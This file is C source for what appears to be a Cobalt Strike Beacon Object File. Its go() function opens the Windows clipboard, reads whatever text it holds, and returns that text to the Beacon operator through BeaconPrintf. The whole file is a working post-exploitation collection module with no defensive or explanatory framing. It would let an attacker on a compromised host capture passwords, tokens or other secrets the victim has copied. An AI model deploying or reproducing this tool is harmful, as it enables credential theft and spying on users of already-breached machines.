#include <windows.h>
#include <string.h>
#include <winuser.h>
#include "beacon.h"

DECLSPEC_IMPORT WINUSERAPI BOOL WINAPI USER32$OpenClipboard(HWND);
DECLSPEC_IMPORT WINUSERAPI HANDLE WINAPI USER32$GetClipboardData(UINT);
DECLSPEC_IMPORT WINUSERAPI BOOL WINAPI USER32$CloseClipboard(void);
DECLSPEC_IMPORT WINUSERAPI BOOL WINAPI USER32$IsClipboardFormatAvailable(UINT);
DECLSPEC_IMPORT WINBASEAPI LPVOID WINAPI KERNEL32$GlobalLock(HGLOBAL);
DECLSPEC_IMPORT WINBASEAPI BOOL WINAPI KERNEL32$GlobalUnlock(HGLOBAL);

void go() {
    HANDLE hClipData = NULL;
    char* pClipText = NULL;
    
    if (!USER32$IsClipboardFormatAvailable(CF_TEXT)) {
        BeaconPrintf(CALLBACK_ERROR, "[!] No text data available in clipboard\n");
        return;
    }
    
    if (!USER32$OpenClipboard(NULL)) {
        BeaconPrintf(CALLBACK_ERROR, "[!] Failed to open clipboard\n");
        return;
    }
    
    hClipData = USER32$GetClipboardData(CF_TEXT);
    if (hClipData == NULL) {
        BeaconPrintf(CALLBACK_ERROR, "[!] Failed to retrieve clipboard data\n");
        USER32$CloseClipboard();
        return;
    }
    
    pClipText = (char*)KERNEL32$GlobalLock(hClipData);
    if (pClipText == NULL) {
        BeaconPrintf(CALLBACK_ERROR, "[!] Failed to lock clipboard data\n");
        USER32$CloseClipboard();
        return;
    }
    
    if (strlen(pClipText) == 0) {
        BeaconPrintf(CALLBACK_OUTPUT, "[*] Clipboard is empty\n");
    } else {
        BeaconPrintf(CALLBACK_OUTPUT, "[+] Clipboard contents:\n%s\n", pClipText);
    }
    
    KERNEL32$GlobalUnlock(hClipData);
    USER32$CloseClipboard();
}
